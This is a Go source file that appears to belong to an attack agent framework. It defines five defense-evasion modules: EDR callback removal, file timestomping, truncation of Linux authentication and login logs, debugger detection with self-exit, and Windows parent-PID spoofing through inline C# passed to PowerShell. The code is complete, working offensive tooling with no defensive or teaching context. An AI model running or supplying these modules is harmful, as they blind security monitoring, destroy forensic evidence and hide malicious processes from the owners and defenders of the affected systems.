package evasion

import (
	"fmt"
	"os"
	"os/exec"
	"runtime"
	"strconv"
	"strings"

	"holoflux/core"
)

func init() {
	core.Register(&WinEDRKill{})
	core.Register(&Timestomp{})
	core.Register(&LinLogClear{})
	core.Register(&AntiDebug{})
	core.Register(&WinPPIDSpoof{})
}

// ── 1. WinEDRKill — EDR callback removal via ObMaster (Windows) ────────────

type WinEDRKill struct{ ctx *core.AgentContext }

func (w *WinEDRKill) Name() string             { return "win_edr_kill" }
func (w *WinEDRKill) Category() string          { return "evasion" }
func (w *WinEDRKill) Tags() []string            { return []string{"evasion", "windows", "admin", "kernel", "high-risk"} }
func (w *WinEDRKill) Platform() []string        { return []string{"windows"} }
func (w *WinEDRKill) RequiresPrivilege() string { return "admin" }
func (w *WinEDRKill) RiskLevel() int            { return 4 }
func (w *WinEDRKill) Dependencies() []string    { return []string{"obmaster"} }
func (w *WinEDRKill) Options() []core.Option {
	return []core.Option{{Name: "TARGET", Type: "string", Default: "all",
		Description: `"notify", "obcb", or "all"`}}
}
func (w *WinEDRKill) Init(ctx *core.AgentContext) error {
	w.ctx = ctx
	if _, ok := ctx.Bridges["obmaster"]; !ok {
		return fmt.Errorf("win_edr_kill: obmaster bridge not available")
	}
	return nil
}
func (w *WinEDRKill) Execute(args map[string]string) (core.Result, error) {
	ob := w.ctx.Bridges["obmaster"]
	target := strings.ToLower(getOpt(args, "TARGET", "all"))
	var results []string
	if target == "notify" || target == "all" {
		out, err := ob.Execute("/ndisable")
		if err != nil {
			return core.Result{Error: fmt.Sprintf("ndisable: %v", err)}, nil
		}
		results = append(results, "[notify] "+out)
	}
	if target == "obcb" || target == "all" {
		out, err := ob.Execute("/obcb", "/disable")
		if err != nil {
			return core.Result{Error: fmt.Sprintf("obcb: %v", err)}, nil
		}
		results = append(results, "[obcb] "+out)
	}
	return core.Result{Success: true, Output: strings.Join(results, "\n")}, nil
}
func (w *WinEDRKill) Cleanup() error { return nil }

// ── 2. Timestomp — File timestamp modification ─────────────────────────────

type Timestomp struct{ ctx *core.AgentContext }

func (t *Timestomp) Name() string             { return "timestomp" }
func (t *Timestomp) Category() string          { return "evasion" }
func (t *Timestomp) Tags() []string            { return []string{"evasion", "anti-forensic"} }
func (t *Timestomp) Platform() []string        { return []string{"*"} }
func (t *Timestomp) RequiresPrivilege() string { return "none" }
func (t *Timestomp) RiskLevel() int            { return 2 }
func (t *Timestomp) Dependencies() []string    { return nil }
func (t *Timestomp) Options() []core.Option {
	return []core.Option{
		{Name: "FILE", Type: "path", Required: true, Description: "target file path"},
		{Name: "TIMESTAMP", Type: "string", Required: true, Description: `format "200601021504.05"`},
	}
}
func (t *Timestomp) Init(ctx *core.AgentContext) error { t.ctx = ctx; return nil }
func (t *Timestomp) Execute(args map[string]string) (core.Result, error) {
	file, ts := args["FILE"], args["TIMESTAMP"]
	if file == "" || ts == "" {
		return core.Result{Error: "FILE and TIMESTAMP required"}, nil
	}
	if _, err := os.Stat(file); os.IsNotExist(err) {
		return core.Result{Error: "file not found: " + file}, nil
	}
	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		psDate := fmtTS(ts)
		ps := fmt.Sprintf(`$f=Get-Item -LiteralPath '%s';$d=[DateTime]::Parse('%s');`+
			`$f.CreationTime=$d;$f.LastWriteTime=$d;$f.LastAccessTime=$d`,
			strings.ReplaceAll(file, "'", "''"), psDate)
		cmd = exec.Command("powershell", "-NoProfile", "-Command", ps)
	} else {
		cmd = exec.Command("touch", "-t", ts, file)
	}
	out, err := cmd.CombinedOutput()
	if err != nil {
		return core.Result{Error: fmt.Sprintf("timestomp: %v\n%s", err, out)}, nil
	}
	return core.Result{Success: true, Output: fmt.Sprintf("timestamps set to %s on %s", ts, file)}, nil
}
func (t *Timestomp) Cleanup() error { return nil }

// fmtTS converts "200601021504.05" -> "2006-01-02 15:04:05"
func fmtTS(ts string) string {
	main, sec := ts, "00"
	if i := strings.Index(ts, "."); i != -1 {
		main, sec = ts[:i], ts[i+1:]
	}
	if len(main) < 12 {
		return ts
	}
	return fmt.Sprintf("%s-%s-%s %s:%s:%s", main[0:4], main[4:6], main[6:8], main[8:10], main[10:12], sec)
}

// ── 3. LinLogClear — Clear authentication logs (Linux) ─────────────────────

type LinLogClear struct{ ctx *core.AgentContext }

func (l *LinLogClear) Name() string             { return "lin_log_clear" }
func (l *LinLogClear) Category() string          { return "evasion" }
func (l *LinLogClear) Tags() []string            { return []string{"evasion", "linux", "admin", "anti-forensic"} }
func (l *LinLogClear) Platform() []string        { return []string{"linux"} }
func (l *LinLogClear) RequiresPrivilege() string { return "root" }
func (l *LinLogClear) RiskLevel() int            { return 3 }
func (l *LinLogClear) Dependencies() []string    { return nil }
func (l *LinLogClear) Options() []core.Option {
	return []core.Option{{Name: "TARGETS", Type: "string", Default: "all",
		Description: `comma-separated: "auth","wtmp","utmp","lastlog", or "all"`}}
}
func (l *LinLogClear) Init(ctx *core.AgentContext) error { l.ctx = ctx; return nil }

var logFiles = map[string]string{
	"auth": "/var/log/auth.log", "wtmp": "/var/log/wtmp",
	"utmp": "/var/run/utmp", "lastlog": "/var/log/lastlog",
}

func (l *LinLogClear) Execute(args map[string]string) (core.Result, error) {
	targets := getOpt(args, "TARGETS", "all")
	var paths []string
	if targets == "all" {
		for _, p := range logFiles {
			paths = append(paths, p)
		}
	} else {
		for _, name := range strings.Split(targets, ",") {
			if p, ok := logFiles[strings.TrimSpace(strings.ToLower(name))]; ok {
				paths = append(paths, p)
			}
		}
	}
	if len(paths) == 0 {
		return core.Result{Error: "no valid targets"}, nil
	}
	var cleared, failed []string
	for _, p := range paths {
		if err := os.Truncate(p, 0); err != nil {
			failed = append(failed, fmt.Sprintf("%s: %v", p, err))
		} else {
			cleared = append(cleared, p)
		}
	}
	out := "cleared: " + strings.Join(cleared, ", ")
	if len(failed) > 0 {
		out += "\nfailed: " + strings.Join(failed, "; ")
	}
	return core.Result{Success: len(cleared) > 0, Output: out}, nil
}

// Cleanup is a no-op: log truncation is irreversible.
func (l *LinLogClear) Cleanup() error { return nil }

// ── 4. AntiDebug — Anti-debugging detection ────────────────────────────────

type AntiDebug struct{ ctx *core.AgentContext }

func (a *AntiDebug) Name() string             { return "anti_debug" }
func (a *AntiDebug) Category() string          { return "evasion" }
func (a *AntiDebug) Tags() []string            { return []string{"evasion", "safe"} }
func (a *AntiDebug) Platform() []string        { return []string{"*"} }
func (a *AntiDebug) RequiresPrivilege() string { return "none" }
func (a *AntiDebug) RiskLevel() int            { return 1 }
func (a *AntiDebug) Dependencies() []string    { return nil }
func (a *AntiDebug) Options() []core.Option {
	return []core.Option{{Name: "ACTION", Type: "string", Default: "detect",
		Description: `"detect" or "exit" (os.Exit if debugger found)`}}
}
func (a *AntiDebug) Init(ctx *core.AgentContext) error { a.ctx = ctx; return nil }
func (a *AntiDebug) Execute(args map[string]string) (core.Result, error) {
	action := getOpt(args, "ACTION", "detect")
	attached, method, err := detectDebugger()
	if err != nil {
		return core.Result{Error: fmt.Sprintf("detection failed: %v", err)}, nil
	}
	status := "no debugger detected"
	if attached {
		status = "debugger detected via " + method
		if action == "exit" {
			if a.ctx.Send != nil {
				a.ctx.Send(core.Result{Success: true, Output: status + " -- exiting"})
			}
			os.Exit(1)
		}
	}
	return core.Result{Success: true, Output: status}, nil
}
func (a *AntiDebug) Cleanup() error { return nil }

func detectDebugger() (bool, string, error) {
	if runtime.GOOS == "windows" {
		return detectDebuggerWin()
	}
	if runtime.GOOS == "linux" {
		return detectDebuggerLinux()
	}
	return false, "", fmt.Errorf("unsupported: %s", runtime.GOOS)
}

func detectDebuggerWin() (bool, string, error) {
	ps := `Add-Type -MemberDefinition '[DllImport("kernel32.dll")]public static extern bool IsDebuggerPresent();' -Name K -Namespace W;` +
		`Add-Type -MemberDefinition '[DllImport("ntdll.dll")]public static extern int NtQueryInformationProcess(IntPtr h,int c,ref IntPtr i,int s,ref int r);' -Name N -Namespace W;` +
		`$d=[W.K]::IsDebuggerPresent();$p=[IntPtr]::Zero;$r=0;` +
		`[void][W.N]::NtQueryInformationProcess([Diagnostics.Process]::GetCurrentProcess().Handle,7,[ref]$p,[IntPtr]::Size,[ref]$r);` +
		`if($d){"IsDebuggerPresent"}elseif($p-ne[IntPtr]::Zero){"DebugPort"}else{"none"}`
	out, err := exec.Command("powershell", "-NoProfile", "-Command", ps).Output()
	if err != nil {
		return false, "", err
	}
	r := strings.TrimSpace(string(out))
	if r != "none" {
		return true, r, nil
	}
	return false, "", nil
}

func detectDebuggerLinux() (bool, string, error) {
	data, err := os.ReadFile("/proc/self/status")
	if err != nil {
		return false, "", err
	}
	for _, line := range strings.Split(string(data), "\n") {
		if strings.HasPrefix(line, "TracerPid:") {
			pid, _ := strconv.Atoi(strings.TrimSpace(line[10:]))
			if pid != 0 {
				return true, fmt.Sprintf("TracerPid=%d", pid), nil
			}
			return false, "", nil
		}
	}
	return false, "", nil
}

// ── 5. WinPPIDSpoof — Parent PID spoofing (Windows) ────────────────────────

type WinPPIDSpoof struct{ ctx *core.AgentContext }

func (w *WinPPIDSpoof) Name() string             { return "win_ppid_spoof" }
func (w *WinPPIDSpoof) Category() string          { return "evasion" }
func (w *WinPPIDSpoof) Tags() []string            { return []string{"evasion", "windows", "admin"} }
func (w *WinPPIDSpoof) Platform() []string        { return []string{"windows"} }
func (w *WinPPIDSpoof) RequiresPrivilege() string { return "admin" }
func (w *WinPPIDSpoof) RiskLevel() int            { return 3 }
func (w *WinPPIDSpoof) Dependencies() []string    { return nil }
func (w *WinPPIDSpoof) Options() []core.Option {
	return []core.Option{
		{Name: "COMMAND", Type: "string", Required: true, Description: "command line to spawn"},
		{Name: "PARENT_PID", Type: "int", Required: true, Description: "PID to spoof as parent"},
	}
}
func (w *WinPPIDSpoof) Init(ctx *core.AgentContext) error { w.ctx = ctx; return nil }
func (w *WinPPIDSpoof) Execute(args map[string]string) (core.Result, error) {
	command, ppid := args["COMMAND"], args["PARENT_PID"]
	if command == "" || ppid == "" {
		return core.Result{Error: "COMMAND and PARENT_PID required"}, nil
	}
	cs := `using System;using System.Runtime.InteropServices;
public class PS{
[DllImport("kernel32.dll",SetLastError=true)]static extern bool InitializeProcThreadAttributeList(IntPtr a,int c,int f,ref IntPtr s);
[DllImport("kernel32.dll",SetLastError=true)]static extern bool UpdateProcThreadAttribute(IntPtr a,uint f,IntPtr at,IntPtr v,IntPtr sz,IntPtr pv,IntPtr rs);
[DllImport("kernel32.dll",SetLastError=true)]static extern bool CreateProcessW([MarshalAs(UnmanagedType.LPWStr)]string app,[MarshalAs(UnmanagedType.LPWStr)]string cmd,IntPtr pa,IntPtr ta,bool ih,uint fl,IntPtr env,IntPtr dir,byte[] si,byte[] pi);
[DllImport("kernel32.dll",SetLastError=true)]static extern IntPtr OpenProcess(uint a,bool i,int p);
[DllImport("kernel32.dll")]static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll",SetLastError=true)]static extern void DeleteProcThreadAttributeList(IntPtr a);
public static string Run(int pp,string cl){
IntPtr hp=OpenProcess(0x1FFFFF,false,pp);
if(hp==IntPtr.Zero)return "ERR:OpenProcess "+Marshal.GetLastWin32Error();
IntPtr sz=IntPtr.Zero;InitializeProcThreadAttributeList(IntPtr.Zero,1,0,ref sz);
IntPtr al=Marshal.AllocHGlobal(sz);
if(!InitializeProcThreadAttributeList(al,1,0,ref sz)){Marshal.FreeHGlobal(al);CloseHandle(hp);return "ERR:InitAttr "+Marshal.GetLastWin32Error();}
IntPtr hv=Marshal.AllocHGlobal(IntPtr.Size);Marshal.WriteIntPtr(hv,hp);
if(!UpdateProcThreadAttribute(al,0,(IntPtr)0x20000,hv,(IntPtr)IntPtr.Size,IntPtr.Zero,IntPtr.Zero)){
DeleteProcThreadAttributeList(al);Marshal.FreeHGlobal(al);Marshal.FreeHGlobal(hv);CloseHandle(hp);return "ERR:UpdAttr "+Marshal.GetLastWin32Error();}
byte[] si=new byte[104];BitConverter.GetBytes(104).CopyTo(si,0);BitConverter.GetBytes(al.ToInt64()).CopyTo(si,96);
byte[] pi=new byte[24];
bool ok=CreateProcessW(null,cl,IntPtr.Zero,IntPtr.Zero,false,0x80000,IntPtr.Zero,IntPtr.Zero,si,pi);
int pid=ok?BitConverter.ToInt32(pi,8):0;int e=ok?0:Marshal.GetLastWin32Error();
DeleteProcThreadAttributeList(al);Marshal.FreeHGlobal(al);Marshal.FreeHGlobal(hv);CloseHandle(hp);
if(!ok)return "ERR:CreateProcess "+e;return "OK:PID="+pid;}}`
	ps := fmt.Sprintf("Add-Type -TypeDefinition @\"\n%s\n\"@ -Language CSharp;[PS]::Run(%s,'%s')",
		cs, ppid, strings.ReplaceAll(command, "'", "''"))
	out, err := exec.Command("powershell", "-NoProfile", "-Command", ps).CombinedOutput()
	if err != nil {
		return core.Result{Error: fmt.Sprintf("ppid spoof: %v\n%s", err, out)}, nil
	}
	r := strings.TrimSpace(string(out))
	if strings.HasPrefix(r, "ERR:") {
		return core.Result{Error: r}, nil
	}
	return core.Result{Success: true, Output: fmt.Sprintf("spawned under parent %s: %s", ppid, r)}, nil
}
func (w *WinPPIDSpoof) Cleanup() error { return nil }

// ── helpers ────────────────────────────────────────────────────────────────

func getOpt(args map[string]string, key, def string) string {
	if v, ok := args[key]; ok && v != "" {
		return strings.ToLower(v)
	}
	return def
}
